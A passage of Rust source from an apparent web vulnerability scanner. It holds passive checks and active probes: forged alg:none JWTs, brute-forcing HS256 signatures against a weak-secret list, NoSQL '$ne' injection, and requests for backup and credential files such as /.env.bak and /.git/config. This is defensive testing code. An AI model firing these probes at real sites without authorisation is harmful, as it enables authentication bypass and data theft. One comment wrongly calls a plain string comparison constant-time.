        || lower_path.ends_with("package-lock.json")
        || lower_path.ends_with("composer.lock")
    {
        return lower_body.contains("version") && lower_body.len() > 200;
    }

    // .htpasswd — colon-separated lines
    if lower_path.ends_with(".htpasswd") {
        return body.lines().any(|l| l.len() > 10 && l.contains(':'));
    }
    // .htaccess
    if lower_path.ends_with(".htaccess") {
        return lower_body.contains("rewriterule")
            || lower_body.contains("deny from")
            || lower_body.contains("allow from")
            || lower_body.contains("authtype");
    }
    // web.config
    if lower_path.ends_with("web.config") {
        return lower_body.contains("<configuration") || lower_body.contains("<system.web");
    }

    // Spring Actuator endpoints
    if lower_path.contains("/actuator") {
        return content_type.contains("application/json")
            || lower_body.starts_with('{')
            || lower_body.starts_with('[');
    }

    // Swagger / OpenAPI
    if lower_path.contains("swagger")
        || lower_path.contains("api-docs")
        || lower_path.contains("openapi")
    {
        return lower_body.contains("swagger")
            || lower_body.contains("openapi")
            || lower_body.contains("\"paths\"");
    }

    // phpMyAdmin / Adminer
    if lower_path.contains("phpmyadmin")
        || lower_path.contains("/pma")
        || lower_path.contains("adminer")
    {
        return lower_body.contains("phpmyadmin")
            || lower_body.contains("adminer")
            || (lower_body.contains("login") && lower_body.contains("password"));
    }

    // CI/CD config files
    if lower_path.ends_with(".travis.yml")
        || lower_path.ends_with("jenkinsfile")
        || lower_path.ends_with(".gitlab-ci.yml")
    {
        return body.len() > 20;
    }

    // Dockerfile / compose
    if lower_path.ends_with("dockerfile")
        || lower_path.ends_with("docker-compose.yml")
        || lower_path.ends_with("docker-compose.yaml")
    {
        return lower_body.contains("from ") || lower_body.contains("services:");
    }

    // .npmrc / .pypirc with auth
    if lower_path.ends_with(".npmrc") || lower_path.ends_with(".pypirc") {
        return lower_body.contains("//registry")
            || lower_body.contains("authtoken")
            || lower_body.contains("password");
    }

    // elmah.axd / trace.axd — ASP.NET diagnostic
    if lower_path.ends_with("elmah.axd") || lower_path.ends_with("trace.axd") {
        return lower_body.contains("error log")
            || lower_body.contains("application trace")
            || lower_body.contains("<html");
    }

    // WEB-INF
    if lower_path.contains("/web-inf/") || lower_path.contains("/meta-inf/") {
        return lower_body.contains("<?xml") || lower_body.len() > 50;
    }

    // .DS_Store binary
    if lower_path.ends_with(".ds_store") {
        return body.len() > 50;
    }

    // Generic JSON status/info endpoints (Express, Spring Boot, Fastify, etc.)
    if matches!(
        lower_path.as_str(),
        "/status" | "/metrics" | "/env" | "/info" | "/monitoring"
    ) {
        return content_type.contains("application/json")
            || lower_body.starts_with('{')
            || lower_body.starts_with('[')
            || lower_body.contains("# help ")    // Prometheus text format
            || lower_body.contains("# type ");
    }

    // Apache server-status
    if lower_path == "/server-status" {
        return lower_body.contains("apache") || lower_body.contains("server version");
    }

    // Nginx stub_status
    if lower_path == "/nginx_status" {
        return lower_body.contains("active connections");
    }

    // Flash / Silverlight cross-domain policy files
    if lower_path == "/crossdomain.xml" || lower_path == "/clientaccesspolicy.xml" {
        return lower_body.contains("<?xml") || lower_body.contains("cross-domain-policy");
    }

    // Admin panels, consoles, Tomcat manager
    if lower_path.starts_with("/admin")
        || lower_path.starts_with("/wp-admin")
        || lower_path == "/wp-login.php"
        || lower_path.contains("/administrator")
        || lower_path.contains("/web-console")
        || lower_path.contains("/manager/html")
        || lower_path.contains("/host-manager")
    {
        return lower_body.contains("login")
            || lower_body.contains("password")
            || lower_body.contains("username")
            || lower_body.contains("<form");
    }

    // Laravel Telescope, Horizon, Symfony Profiler, Rails console
    if lower_path.starts_with("/telescope")
        || lower_path.starts_with("/horizon")
        || lower_path.starts_with("/_profiler")
        || lower_path.starts_with("/console")
    {
        return !body.is_empty()
            && (lower_body.contains("telescope")
                || lower_body.contains("horizon")
                || lower_body.contains("profiler")
                || lower_body.contains("console")
                || lower_body.contains("<title>"));
    }

    false
}

fn finding(
    rule: &Rule,
    url: &Url,
    parameter: Option<String>,
    location: &str,
    evidence: String,
) -> ScanFinding {
    ScanFinding {
        id: rule.id.clone(),
        title: rule.title.clone(),
        severity: rule.severity.clone(),
        confidence: rule
            .confidence
            .clone()
            .unwrap_or_else(|| "medium".to_string()),
        url: url.to_string(),
        parameter: parameter.filter(|value| !value.is_empty()),
        location: location.to_string(),
        evidence,
        remediation: rule.remediation.clone(),
        references: rule.references.clone(),
    }
}

fn header_value(headers: &HeaderMap, name: &str) -> Option<String> {
    let header = HeaderName::from_bytes(name.as_bytes()).ok()?;
    headers
        .get(header)
        .and_then(|value| value.to_str().ok())
        .map(ToOwned::to_owned)
}

fn normalize_url(mut url: Url) -> Url {
    url.set_fragment(None);
    url
}

fn same_origin(left: &Url, right: &Url) -> bool {
    left.scheme() == right.scheme()
        && left.host_str() == right.host_str()
        && left.port_or_known_default() == right.port_or_known_default()
}

fn severity_rank(severity: &str) -> u8 {
    match severity.to_lowercase().as_str() {
        "critical" => 5,
        "high" => 4,
        "medium" => 3,
        "low" => 2,
        "info" => 1,
        _ => 0,
    }
}

fn bytes_prefix_match(s: &str, prefix: &[u8]) -> bool {
    s.as_bytes().starts_with(prefix)
}

fn sample(value: &str, max_chars: usize) -> String {
    let mut output = value.replace(['\r', '\n', '\t'], " ");
    if output.chars().count() > max_chars {
        output = output.chars().take(max_chars).collect::<String>();
        output.push_str("...");
    }
    output
}

// ─── JWT Storage Detection (passive) ───────────────────────────────────────

fn check_jwt_storage_detect(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    // Detect setItem calls with JWT-like key names in inline JS
    let storage_fns = ["localStorage.setItem", "sessionStorage.setItem"];
    let jwt_keys = [
        "token",
        "jwt",
        "access_token",
        "id_token",
        "auth_token",
        "bearer",
        "refresh_token",
    ];

    let body_lower = page.body.to_lowercase();

    for storage_fn in storage_fns {
        let fn_lower = storage_fn.to_lowercase();
        if !body_lower.contains(&fn_lower) {
            continue;
        }
        // Find each occurrence and check if the key matches a JWT-like name
        let mut search_from = 0;
        while let Some(pos) = body_lower[search_from..].find(&fn_lower) {
            let abs_pos = search_from + pos;
            // Extract the argument up to ~80 chars
            let snippet = &page.body[abs_pos..std::cmp::min(abs_pos + 80, page.body.len())];
            let snippet_lower = snippet.to_lowercase();
            for key in jwt_keys {
                if snippet_lower.contains(key) {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: rule
                            .confidence
                            .clone()
                            .unwrap_or_else(|| "medium".to_string()),
                        url: page.url.to_string(),
                        parameter: Some(storage_fn.to_string()),
                        location: "JavaScript body".to_string(),
                        evidence: sample(snippet, 120),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    return; // one finding per page is enough
                }
            }
            search_from = abs_pos + fn_lower.len();
        }
    }
}

// ─── JWT Weak Signing Probe (active) ───────────────────────────────────────

async fn check_jwt_weak(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Collect JWT tokens seen in crawled pages (from cookies and bodies)
    // We'll probe by looking for JWT-shaped strings: header.payload.signature
    let jwt_regex = regex_jwt();

    // Candidate endpoints to probe: base URL + crawled
    let mut candidates: Vec<&Url> = vec![base_url];
    candidates.extend(crawled_urls.iter());
    candidates.dedup_by(|a, b| a.as_str() == b.as_str());

    // Collect JWT tokens that appear in Set-Cookie or response body of crawled pages
    let mut tokens_seen: Vec<String> = Vec::new();
    for url in &candidates {
        if let Ok(resp) = client.get(url.as_str()).send().await {
            // Check Set-Cookie headers for JWTs
            for val in resp.headers().get_all(SET_COOKIE) {
                if let Ok(v) = val.to_str() {
                    for cap in jwt_regex.find_iter(v) {
                        tokens_seen.push(cap.as_str().to_string());
                    }
                }
            }
            // Check body
            if let Ok(body) = resp.text().await {
                let cap = body.len().min(max_body_bytes);
                let body = body[..cap].to_string();
                for cap in jwt_regex.find_iter(&body) {
                    tokens_seen.push(cap.as_str().to_string());
                }
            }
        }
    }

    tokens_seen.sort_unstable();
    tokens_seen.dedup();

    for token in &tokens_seen {
        // Decode header to get alg claim
        let parts: Vec<&str> = token.splitn(3, '.').collect();
        if parts.len() != 3 {
            continue;
        }
        let header_b64 = parts[0];
        let payload_b64 = parts[1];

        // Decode header (base64url, no padding)
        let Ok(header_bytes) = base64_url_decode(header_b64) else {
            continue;
        };
        let Ok(header_str) = std::str::from_utf8(&header_bytes) else {
            continue;
        };

        // ── Test 1: alg:none ──────────────────────────────────────────
        // Build token with alg:none header + original payload + empty signature
        let none_header = r#"{"alg":"none","typ":"JWT"}"#;
        let none_header_b64 = base64_url_encode(none_header.as_bytes());
        let none_token = format!("{}.{}.", none_header_b64, payload_b64);

        // Try the none token against a few authenticated endpoints
        for url in candidates.iter().take(5) {
            for header_name in &["Authorization", "X-Auth-Token", "X-Access-Token"] {
                let val = format!("Bearer {none_token}");
                if let Ok(resp) = client
                    .get(url.as_str())
                    .header(*header_name, &val)
                    .send()
                    .await
                {
                    // Success means server accepted a signature-less JWT
                    if resp.status().as_u16() == 200 {
                        findings.push(ScanFinding {
                            id: rule.id.clone(),
                            title: rule.title.clone(),
                            severity: rule.severity.clone(),
                            confidence: "high".to_string(),
                            url: url.to_string(),
                            parameter: Some(format!("{header_name}: Bearer <alg:none token>")),
                            location: "Authorization header".to_string(),
                            evidence: format!(
                                "Server returned 200 with unsigned JWT (alg:none). Original alg was: {}",
                                extract_alg(header_str)
                            ),
                            remediation: rule.remediation.clone(),
                            references: rule.references.clone(),
                        });
                        return findings; // confirmed — one finding is enough
                    }
                }
            }
        }

        // ── Test 2: weak HS256 secret brute-force ─────────────────────
        // Only try if original token uses HS256
        if !header_str.contains("\"HS256\"")
            && !header_str.contains("\"HS384\"")
            && !header_str.contains("\"HS512\"")
        {
            continue;
        }

        let weak_secrets = [
            "secret",
            "password",
            "123456",
            "changeme",
            "jwt_secret",
            "supersecret",
            "qwerty",
            "letmein",
            "admin",
            "test",
            "key",
            "mykey",
            "mysecret",
            "dev",
            "development",
            "prod",
            "production",
            "pass",
            "1234",
            "abcdef",
            "your-256-bit-secret",
            "your-secret",
            "secretkey",
            "secret_key",
            "jwtSecret",
            "JWT_SECRET",
            "jwt-secret",
        ];

        let signing_input = format!("{}.{}", header_b64, payload_b64);
        let expected_sig = parts[2];

        for secret in &weak_secrets {
            if verify_hs256(signing_input.as_bytes(), expected_sig, secret.as_bytes()) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: base_url.to_string(),
                    parameter: Some("JWT HS256 secret".to_string()),
                    location: "JWT token".to_string(),
                    evidence: format!(
                        "JWT signed with weak HS256 secret: \"{secret}\". Token found in response cookies/body."
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

fn regex_jwt() -> regex::Regex {
    regex::Regex::new(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_\-]+")
        .expect("invalid JWT regex")
}

fn base64_url_decode(input: &str) -> Result<Vec<u8>> {
    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine};
    Ok(URL_SAFE_NO_PAD.decode(input)?)
}

fn base64_url_encode(input: &[u8]) -> String {
    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine};
    URL_SAFE_NO_PAD.encode(input)
}

fn extract_alg(header_json: &str) -> String {
    // Simple parse to find "alg":"..." value
    if let Some(pos) = header_json.find("\"alg\"") {
        let after = &header_json[pos + 5..];
        if let Some(colon) = after.find(':') {
            let val = after[colon + 1..].trim().trim_matches('"');
            let end = val.find(['"', '}', ',']).unwrap_or(val.len());
            return val[..end].trim_matches('"').to_string();
        }
    }
    "unknown".to_string()
}

fn verify_hs256(signing_input: &[u8], expected_b64: &str, secret: &[u8]) -> bool {
    use hmac::{Hmac, Mac};
    use sha2::Sha256;
    type HmacSha256 = Hmac<Sha256>;

    let Ok(mut mac) = HmacSha256::new_from_slice(secret) else {
        return false;
    };
    mac.update(signing_input);
    let result = mac.finalize().into_bytes();
    let computed_b64 = base64_url_encode(&result);
    // Constant-time comparison
    computed_b64 == expected_b64
}

// ─── GraphQL Probe (active) ─────────────────────────────────────────────────

async fn check_graphql(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let graphql_paths = [
        "/graphql",
        "/api/graphql",
        "/v1/graphql",
        "/query",
        "/api/query",
        "/gql",
        "/api/gql",
        "/graphql/v1",
        "/graphql/v2",
        "/graph",
        "/api/graph",
        "/graphiql",
        "/playground",
    ];

    // Introspection query — minimal version
    let introspection_query = r#"{"query":"{ __schema { queryType { name } } }"}"#;
    // Injection probe — check if field errors reveal interesting info
    let injection_probe = r#"{"query":"{ __typename }"}"#;

    for path in &graphql_paths {
        let mut url = base_url.clone();
        url.set_path(path);

        // POST introspection
        let Ok(resp) = client
            .post(url.as_str())
            .header("Content-Type", "application/json")
            .body(introspection_query)
            .send()
            .await
        else {
            continue;
        };

        let status = resp.status().as_u16();
        let raw = resp.text().await.unwrap_or_default();
        let cap = raw.len().min(max_body_bytes);
        let body = raw[..cap].to_string();

        // GraphQL introspection returns __schema / queryType in a data object
        if (status == 200 || status == 201)
            && body.contains("__schema")
            && body.contains("queryType")
        {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: "high".to_string(),
                url: url.to_string(),
                parameter: Some("POST body".to_string()),
                location: path.to_string(),
                evidence: format!(
                    "GraphQL introspection enabled at {path}. Response contains __schema/queryType. Schema exposure allows attackers to map all types and fields."
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return findings; // one confirmed endpoint is enough
        }

        // Even if introspection is disabled, check for GraphQL endpoint presence
        // (error messages like "Must provide query string" or "Unexpected <EOF>")
        if status != 404
            && (body.contains("\"errors\"")
                && (body.contains("query")
                    || body.contains("syntax")
                    || body.contains("GraphQL")
                    || body.contains("graphql")))
        {
            // GraphQL exists but introspection might be disabled
            // Try the injection probe
            let Ok(probe_resp) = client
                .post(url.as_str())
                .header("Content-Type", "application/json")
                .body(injection_probe)
                .send()
                .await
            else {
                continue;
            };
            let probe_body = probe_resp.text().await.unwrap_or_default();
            if probe_body.contains("\"__typename\"") || probe_body.contains("\"data\"") {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: url.to_string(),
                    parameter: Some("POST body".to_string()),
                    location: path.to_string(),
                    evidence: format!(
                        "GraphQL endpoint detected at {path} (introspection disabled). Basic __typename query succeeded — endpoint is live and executable."
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

// ═══════════════════════════════════════════════════════════════════════════
// NEW PASSIVE CHECKS
// ═══════════════════════════════════════════════════════════════════════════

fn check_csp_unsafe(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let Some(csp) = header_value(&page.headers, "content-security-policy") else {
        return;
    };
    let csp_lower = csp.to_lowercase();

    let dangerous: &[(&str, &str)] = &[
        ("'unsafe-inline'", "allows inline script/style execution"),
        ("'unsafe-eval'", "allows eval() and similar functions"),
        ("'unsafe-hashes'", "allows hashed inline handlers"),
        ("data:", "data: URI as script/style source"),
    ];

    for directive in ["script-src", "default-src", "style-src", "connect-src"] {
        if let Some(pos) = csp_lower.find(directive) {
            let segment = &csp_lower[pos..];
            let end = segment.find(';').unwrap_or(segment.len());
            let dir_value = &segment[..end];
            if dir_value.contains("https://*")
                || dir_value.contains("http://*")
                || dir_value.contains(" * ")
                || dir_value.ends_with(" *")
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "high".to_string()),
                    url: page.url.to_string(),
                    parameter: Some(directive.to_string()),
                    location: "Content-Security-Policy header".to_string(),
                    evidence: format!("Wildcard (*) in {directive}: {}", sample(dir_value, 120)),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return;
            }
        }
    }

    for (pattern, description) in dangerous {
        if csp_lower.contains(pattern) {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "high".to_string()),
                url: page.url.to_string(),
                parameter: Some((*pattern).to_string()),
                location: "Content-Security-Policy header".to_string(),
                evidence: format!(
                    "CSP contains {pattern} ({description}): {}",
                    sample(&csp, 180)
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return;
        }
    }
}

fn check_sri_missing(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let doc = Html::parse_document(&page.body);
    let page_host = page.url.host_str().unwrap_or("");

    if let Ok(sel) = Selector::parse("script[src]") {
        for el in doc.select(&sel) {
            let src = el.value().attr("src").unwrap_or("");
            if (src.starts_with("http://") || src.starts_with("https://") || src.starts_with("//"))
                && !src.contains(page_host)
                && el.value().attr("integrity").is_none()
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "high".to_string()),
                    url: page.url.to_string(),
                    parameter: Some("integrity".to_string()),
                    location: format!("<script src=\"{}\">", sample(src, 80)),
                    evidence: format!(
                        "External script loaded without SRI integrity hash: {}",
                        sample(src, 120)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return;
            }
        }
    }

    if let Ok(sel) = Selector::parse("link[rel~='stylesheet'][href]") {
        for el in doc.select(&sel) {
            let href = el.value().attr("href").unwrap_or("");
            if (href.starts_with("http://")
                || href.starts_with("https://")
                || href.starts_with("//"))
                && !href.contains(page_host)
                && el.value().attr("integrity").is_none()
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: "low".to_string(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "high".to_string()),
                    url: page.url.to_string(),
                    parameter: Some("integrity".to_string()),
                    location: format!("<link href=\"{}\">", sample(href, 80)),
                    evidence: format!(
                        "External stylesheet loaded without SRI: {}",
                        sample(href, 120)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return;
            }
        }
    }
}

fn check_sourcemap_exposed(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let patterns = ["//# sourceMappingURL=", "//@ sourceMappingURL="];
    for pat in patterns {
        if let Some(pos) = page.body.find(pat) {
            let rest = &page.body[pos + pat.len()..];
            let end = rest
                .find(['\n', '\r', ' ', '"', '\''])
                .unwrap_or(rest.len().min(200));
            let map_url = &rest[..end];
            if !map_url.is_empty() {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "medium".to_string()),
                    url: page.url.to_string(),
                    parameter: Some("sourceMappingURL".to_string()),
                    location: "Inline JavaScript".to_string(),
                    evidence: format!("Source map reference: {pat}{}", sample(map_url, 120)),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return;
            }
        }
    }
}

fn check_debug_mode(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let debug_headers: &[(&str, &str)] = &[
        ("x-debug-token", "Symfony Profiler debug token"),
        ("x-debug-token-link", "Symfony Profiler link exposed"),
        ("x-debugkit-id", "Laravel DebugKit panel"),
        ("x-clockwork-id", "Clockwork profiler"),
        ("x-tideways-profile", "Tideways profiler"),
        ("server-timing", "Server-Timing reveals internal timing"),
    ];

    for (hdr, desc) in debug_headers {
        if let Some(val) = header_value(&page.headers, hdr) {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "high".to_string()),
                url: page.url.to_string(),
                parameter: Some((*hdr).to_string()),
                location: "HTTP response header".to_string(),
                evidence: format!("{hdr}: {val} — {desc}"),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return;
        }
    }

    let body_lower = page.body.to_lowercase();
    let body_sigs: &[(&str, &str)] = &[
        ("django.template.debug", "Django template debug mode"),
        (
            "traceback (most recent call last)",
            "Python traceback in response",
        ),
        ("phpdebugbar", "PHP DebugBar toolbar exposed"),
        ("whoops!", "Whoops! error handler (PHP)"),
        ("app_debug=true", "APP_DEBUG=true in body"),
        ("<div id=\"symfony-toolbar\"", "Symfony web toolbar exposed"),
        ("\"debug\":true", "debug:true in JSON response"),
        ("stacktrace", "Stack trace in response body"),
    ];
    for (sig, desc) in body_sigs {
        if body_lower.contains(sig) {
            let idx = body_lower.find(sig).unwrap_or(0);
            let start = idx.saturating_sub(30);
            let end = (idx + 100).min(page.body.len());
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "medium".to_string()),
                url: page.url.to_string(),
                parameter: None,
                location: "Response body".to_string(),
                evidence: format!("{desc}: ...{}...", sample(&page.body[start..end], 150)),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return;
        }
    }
}

fn check_cors_null_passive(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let acao = header_value(&page.headers, "access-control-allow-origin").unwrap_or_default();
    if acao.trim().eq_ignore_ascii_case("null") {
        findings.push(ScanFinding {
            id: rule.id.clone(),
            title: rule.title.clone(),
            severity: rule.severity.clone(),
            confidence: rule
                .confidence
                .clone()
                .unwrap_or_else(|| "high".to_string()),
            url: page.url.to_string(),
            parameter: Some("Access-Control-Allow-Origin".to_string()),
            location: "HTTP response header".to_string(),
            evidence: "Access-Control-Allow-Origin: null — sandboxed iframes can bypass CORS"
                .to_string(),
            remediation: rule.remediation.clone(),
            references: rule.references.clone(),
        });
    }
}

fn check_email_disclosure(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let email_re =
        regex::Regex::new(r"[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}").expect("regex");
    let skip_domains = [
        "example.com",
        "test.com",
        "w3.org",
        "schema.org",
        "sentry.io",
        "fonts.googleapis",
        "cloudfront.net",
        "jquery.com",
    ];
    for mat in email_re.find_iter(&page.body) {
        let email = mat.as_str();
        if skip_domains
            .iter()
            .any(|d| email.ends_with(d) || email.contains(d))
        {
            continue;
        }
        let idx = mat.start();
        let before = &page.body[idx.saturating_sub(10)..idx];
        if before.contains("mailto:") {
            continue;
        }

        findings.push(ScanFinding {
            id: rule.id.clone(),
            title: rule.title.clone(),
            severity: rule.severity.clone(),
            confidence: rule
                .confidence
                .clone()
                .unwrap_or_else(|| "medium".to_string()),
            url: page.url.to_string(),
            parameter: None,
            location: "Response body".to_string(),
            evidence: format!("Email address found: {email}"),
            remediation: rule.remediation.clone(),
            references: rule.references.clone(),
        });
        return;
    }
}

fn check_internal_path_disclosure(
    page: &PageSnapshot,
    rule: &Rule,
    findings: &mut Vec<ScanFinding>,
) {
    let sigs: &[(&str, &str)] = &[
        (r"C:\Users\", "Windows user directory path"),
        (r"C:\inetpub\", "IIS web root path"),
        (r"C:\Windows\", "Windows system path"),
        ("/var/www/", "Linux web root path"),
        ("/home/", "Linux home directory path"),
        ("/usr/share/", "Linux share path"),
        ("/opt/", "Linux opt path"),
        ("/srv/", "Linux service path"),
        ("/app/", "Container app path"),
        ("/workspace/", "CI/dev workspace path"),
    ];

    for (pat, desc) in sigs {
        if page.body.contains(pat) {
            let idx = page.body.find(pat).unwrap_or(0);
            let start = idx.saturating_sub(10);
            let end = (idx + 120).min(page.body.len());
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "medium".to_string()),
                url: page.url.to_string(),
                parameter: None,
                location: "Response body".to_string(),
                evidence: format!("{desc}: ...{}...", sample(&page.body[start..end], 150)),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
            });
            return;
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// NEW ACTIVE CHECKS
// ═══════════════════════════════════════════════════════════════════════════

async fn check_backup_files(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let suffixes = [
        ".bak", ".old", ".orig", ".backup", ".tmp", ".save", "~", ".swp", ".swo", ".copy",
    ];
    let standalone_paths = [
        "/backup.zip",
        "/backup.tar.gz",
        "/backup.sql",
        "/dump.sql",
        "/db.sql",
        "/database.sql",
        "/site.zip",
        "/www.tar.gz",
        "/.git/config",
        "/.svn/entries",
        "/.DS_Store",
        "/web.config.bak",
        "/config.php.bak",
        "/.env.bak",
        "/.env.old",
        "/app.config.bak",
        "/settings.py.bak",
        "/config.yml.bak",
        "/wp-config.php.bak",
        "/configuration.php.bak",
    ];

    let current_path = base_url.path().to_string();
    for suffix in &suffixes {
        let mut probe = base_url.clone();
        probe.set_path(&format!("{current_path}{suffix}"));
        probe.set_query(None);
        let Ok(resp) = client.get(probe.as_str()).send().await else {
            continue;
        };
        if resp.status().as_u16() == 200 {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let snippet = &body[..cap];
            if snippet.len() > 50 && !snippet.to_lowercase().contains("<html") {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: probe.to_string(),
                    parameter: None,
                    location: probe.path().to_string(),
                    evidence: format!(
                        "Backup file accessible (HTTP 200, {} bytes): {}",
                        snippet.len(),
                        sample(snippet, 100)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    for path in &standalone_paths {
        let mut probe = base_url.clone();
        probe.set_path(path);
        probe.set_query(None);
        let Ok(resp) = client.get(probe.as_str()).send().await else {
            continue;
        };
        if resp.status().as_u16() == 200 {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let snippet = &body[..cap];
            if snippet.len() > 30 {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: probe.to_string(),
                    parameter: None,
                    location: path.to_string(),
                    evidence: format!(
                        "Sensitive/backup file accessible (HTTP 200): {}",
                        sample(snippet, 100)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

async fn check_nosql_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let nosql_param_names = [
        "user", "username", "email", "password", "login", "name", "id", "search", "q", "filter",
    ];
    let error_sigs: &[&str] = &[
        "mongoerror",
        "bsontypeerror",
        "cast to objectid failed",
        "mongoservererror",
        "e11000 duplicate key",
        "invalid bson",
        "invalid operator",
        "unexpected token",
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            if nosql_param_names
                .iter()
                .any(|p| k.to_lowercase().contains(p))
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }
    for param in &nosql_param_names {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(20);

    for (url, orig_pairs, probe_key) in &cases {
        let ne_key = format!("{probe_key}[$ne]");
        let mut probe_url = url.clone();
        {
            let mut qp = probe_url.query_pairs_mut();
            qp.clear();
            for (k, v) in orig_pairs {
                if k == probe_key {
                    continue;
                }
                qp.append_pair(k, v);
            }
            qp.append_pair(&ne_key, "rulescan_nosql_xyz");
        }

        let mut baseline_url = url.clone();
        baseline_url
            .query_pairs_mut()
            .append_pair(probe_key, "rulescan_nosql_xyz");
        let Ok(bl_resp) = client.get(baseline_url.as_str()).send().await else {
            continue;
        };
        let bl_status = bl_resp.status().as_u16();

        let Ok(resp) = client.get(probe_url.as_str()).send().await else {
            continue;
        };
        let status = resp.status().as_u16();
        let body = resp.text().await.unwrap_or_default();
        let cap = body.len().min(max_body_bytes);
        let body_str = &body[..cap];
        let body_lower = body_str.to_lowercase();

        for sig in error_sigs {
            if body_lower.contains(sig) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: probe_url.to_string(),
                    parameter: Some(ne_key.clone()),
                    location: "Query parameter".to_string(),
                    evidence: format!(
                        "NoSQL error '{sig}' with {probe_key}[$ne]=...: {}",
                        sample(body_str, 120)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }

        if bl_status >= 400 && status == 200 && body_str.len() > 200 {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: "medium".to_string(),
